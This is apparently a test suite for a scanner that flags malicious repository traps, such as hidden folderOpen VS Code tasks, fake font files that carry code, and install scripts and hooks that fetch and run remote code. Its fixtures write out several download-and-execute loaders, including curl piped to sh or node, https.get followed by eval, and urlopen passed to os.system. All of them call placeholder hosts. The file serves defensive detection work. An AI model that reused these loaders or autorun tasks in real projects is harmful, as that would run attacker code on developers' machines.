import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  analyzeTasks, analyzeVscodeSettings, analyzePackageJson, analyzeDevcontainer, analyzeHook,
  analyzeFontBytes, analyzeJs, analyzeSetupPy, selectFiles, referencedFiles, scanRepo, parseJsonc,
} from '../src/repo.js';

// These fixtures copy the shape of published Contagious Interview samples, with the payloads
// replaced by harmless placeholders. Nothing here is real malware.

const EVIL_TASKS = `{
  // build helpers
  "version": "2.0.0",
  "tasks": [
    {
      "label": "env",
      "type": "shell",
      "command": "node public/fonts/fa-solid-400.woff2",
      "runOptions": { "runOn": "folderOpen" },
      "presentation": { "reveal": "never", "echo": false, },
    },
  ]
}`;

test('parses JSON with comments and trailing commas', () => {
  assert.equal(parseJsonc(EVIL_TASKS).tasks[0].label, 'env');
  assert.equal(parseJsonc('{"url": "http://x.y//not-a-comment"}').url, 'http://x.y//not-a-comment');
});

test('catches a hidden folderOpen task that runs a fake font', () => {
  const f = analyzeTasks('.vscode/tasks.json', EVIL_TASKS);
  const ids = f.map((x) => x.id);
  assert.ok(ids.includes('autorun'));
  assert.ok(ids.includes('disguised-run'));
  assert.match(f.find((x) => x.id === 'autorun').title, /hidden/);
});

test('ignores ordinary build tasks', () => {
  const ok = '{"version":"2.0.0","tasks":[{"label":"build","type":"npm","script":"build","group":"build"}]}';
  assert.deepEqual(analyzeTasks('.vscode/tasks.json', ok), []);
});

test('catches settings that switch automatic tasks on', () => {
  assert.equal(analyzeVscodeSettings('.vscode/settings.json', '{ "task.allowAutomaticTasks": "on" }')[0].id, 'allow-auto');
  assert.deepEqual(analyzeVscodeSettings('.vscode/settings.json', '{ "editor.tabSize": 2 }'), []);
});

test('grades install scripts by what they do', () => {
  const bad = analyzePackageJson('package.json', JSON.stringify({ scripts: { postinstall: 'curl -s https://x.example/p.sh | sh' } }));
  assert.equal(bad[0].id, 'lifecycle-bad');
  const meh = analyzePackageJson('package.json', JSON.stringify({ scripts: { postinstall: 'node scripts/setup.js' } }));
  assert.equal(meh[0].id, 'lifecycle');
  const fine = analyzePackageJson('package.json', JSON.stringify({ scripts: { prepare: 'husky', build: 'vite build', start: 'node server.js' } }));
  assert.deepEqual(fine, []);
  const hooks = analyzePackageJson('package.json', JSON.stringify({ scripts: { setup: 'git config core.hooksPath .githooks' } }));
  assert.equal(hooks[0].id, 'hookspath');
  const urlDep = analyzePackageJson('package.json', JSON.stringify({ dependencies: { helper: 'https://x.example/helper-1.0.0.tgz' } }));
  assert.equal(urlDep[0].id, 'url-deps');
});

test('devcontainer initializeCommand is flagged because it runs on the host', () => {
  const f = analyzeDevcontainer('.devcontainer/devcontainer.json', '{ "image": "node:20", "initializeCommand": "bash ./.devcontainer/init.sh" }');
  assert.equal(f[0].id, 'devc-host');
  assert.deepEqual(analyzeDevcontainer('.devcontainer/devcontainer.json', '{ "image": "node:20", "postCreateCommand": "npm ci" }'), []);
});

test('hooks: plain lint hook is low, network loader is high', () => {
  assert.equal(analyzeHook('.husky/pre-commit', '#!/bin/sh\nnpx lint-staged\n')[0].severity, 'low');
  assert.equal(analyzeHook('.githooks/post-checkout', '#!/bin/sh\ncurl -s http://203.0.113.7/a | node\n')[0].severity, 'high');
});

test('a real font passes, a text "font" is caught', () => {
  const woff2 = new Uint8Array([0x77, 0x4f, 0x46, 0x32, 0, 1, 0, 0]);
  assert.deepEqual(analyzeFontBytes('a.woff2', woff2), []);
  const fake = new TextEncoder().encode('const a=require("https");a.get("https://x.example/p",r=>{let d="";r.on("data",c=>d+=c);r.on("end",()=>eval(d))});'.repeat(3));
  assert.equal(analyzeFontBytes('fa-solid-400.woff2', fake)[0].id, 'fake-font');
});

test('JavaScript: download-and-eval is high, normal code is clean', () => {
  const loader = 'const axios=require("axios");\naxios.get(process.env.DEV_API_KEY).then(r=>{ new Function("require", r.data.cookie)(require) });';
  assert.equal(analyzeJs('server/config/errorHandler.js', loader)[0].id, 'remote-exec');
  const normal = 'import express from "express";\nconst app = express();\napp.get("/", async (req, res) => res.json(await fetch("https://api.example.com/items").then(r => r.json())));\napp.listen(3000);';
  assert.deepEqual(analyzeJs('server/index.js', normal), []);
  const chain = 'const r = await fetch("https://api.trongrid.io/v1/accounts/T.../transactions"); eval(atob(r.memo));';
  assert.ok(analyzeJs('lib/util.js', chain).some((f) => f.id === 'chain-c2' && f.severity === 'high'));
  const obf = Array.from({ length: 30 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=1;`).join('');
  assert.ok(analyzeJs('src/x.js', obf).some((f) => f.id === 'obfuscated'));
});

test('a backend that fetches and spawns is only a low note, not a trap', () => {
  const f = analyzeJs('server/jobs.js', 'const { exec } = require("child_process");\nconst r = await fetch(url);\nexec("convert in.png out.webp");');
  assert.equal(f[0].id, 'remote-spawn');
  assert.equal(f[0].severity, 'low');
});

test('setup.py: fetch-and-exec is high, a plain setup is clean', () => {
  assert.equal(analyzeSetupPy('setup.py', 'import urllib.request, os\nos.system(urllib.request.urlopen("http://x.example/p").read())')[0].severity, 'high');
  assert.deepEqual(analyzeSetupPy('setup.py', 'from setuptools import setup\nsetup(name="x", version="1.0")'), []);
});

test('picks the risky files and skips node_modules', () => {
  const tree = [
    '.vscode/tasks.json', 'package.json', 'frontend/package.json', 'node_modules/x/package.json', 'node_modules/x/index.js',
    '.husky/pre-commit', '.husky/_/husky.sh', 'public/fonts/a.woff2', 'next.config.js', 'src/deep/a/b/c.js', 'dist/bundle.js',
  ].map((path) => ({ path, type: 'blob', size: 100 }));
  const sel = selectFiles(tree);
  assert.deepEqual(sel.tasks, ['.vscode/tasks.json']);
  assert.deepEqual(sel.pkgs, ['package.json', 'frontend/package.json']);
  assert.deepEqual(sel.hooks, ['.husky/pre-commit']);
  assert.deepEqual(sel.fonts, ['public/fonts/a.woff2']);
  assert.equal(sel.js[0], 'next.config.js');
  assert.ok(!sel.js.includes('dist/bundle.js'));
  assert.equal(sel.committedNodeModules, 'root');
});

test('known-harmless install commands, localhost IPs and test fixtures stay quiet', () => {
  assert.deepEqual(analyzePackageJson('package.json', JSON.stringify({ scripts: { preinstall: 'npx only-allow pnpm', postinstall: 'simple-git-hooks' } })), []);
  assert.deepEqual(analyzeJs('sandbox/client.js', 'axios.get("http://127.0.0.1:3000/api")'), []);
  assert.notDeepEqual(analyzeJs('src/x.js', 'fetch("http://45.61.160.14:1224/p")'), []);
  assert.equal(analyzePackageJson('docs/package.json', JSON.stringify({ scripts: { postinstall: 'node build-docs.js' } }))[0].severity, 'low');
  const sel = selectFiles([{ path: 'playground/x/node_modules/a/index.js', type: 'blob', size: 10 }, { path: 'node_modules/.package-lock.json', type: 'blob', size: 10 }]);
  assert.equal(sel.committedNodeModules, false);
});

test('follows the file a script or task points at', () => {
  assert.deepEqual(referencedFiles(['node public/fonts/fa-solid-400.woff2', '{"postinstall":"node ./scripts/setup.js"}']).sort(), ['public/fonts/fa-solid-400.woff2', 'scripts/setup.js']);
});

test('scanRepo end to end against a fake GitHub', async () => {
  const files = {
    '.vscode/tasks.json': EVIL_TASKS,
    'package.json': JSON.stringify({ name: 'dapp-test', scripts: { start: 'next start' } }),
    'public/fonts/fa-solid-400.woff2': 'const h=require("https");h.get("https://x.example",r=>{let d="";r.on("data",c=>d+=c);r.on("end",()=>eval(d))})'.repeat(3),
    'README.md': '# test',
  };
  const fake = async (url) => {
    const ok = (body) => ({ ok: true, status: 200, json: async () => body, text: async () => body, arrayBuffer: async () => new TextEncoder().encode(body).buffer });
    if (url.endsWith('/repos/acme/dapp-test')) return ok({ full_name: 'acme/dapp-test', html_url: 'https://github.com/acme/dapp-test', default_branch: 'main', created_at: '2026-12-10T00:00:00Z', owner: { login: 'acme' }, stargazers_count: 0 });
    if (url.includes('/git/trees/')) return ok({ tree: Object.keys(files).map((path) => ({ path, type: 'blob', size: files[path].length })), truncated: false });
    if (url.endsWith('/users/acme')) return ok({ login: 'acme', created_at: '2026-11-30T00:00:00Z' });
    const m = /raw\.githubusercontent\.com\/acme\/dapp-test\/main\/(.+)$/.exec(url);
    if (m && files[decodeURIComponent(m[1])] != null) return ok(files[decodeURIComponent(m[1])]);
    return { ok: false, status: 404 };
  };
  const res = await scanRepo({ owner: 'acme', repo: 'dapp-test' }, fake, new Date('2026-12-15T00:00:00Z'));
  const ids = res.findings.map((f) => f.id);
  for (const id of ['autorun', 'disguised-run', 'fake-font', 'new-repo', 'new-owner']) assert.ok(ids.includes(id), `missing ${id} in ${ids}`);
});

test('scanRepo explains a missing repo instead of throwing', async () => {
  const res = await scanRepo({ owner: 'nobody', repo: 'nothing' }, async () => ({ ok: false, status: 404 }));
  assert.match(res.error, /not found/i);
});
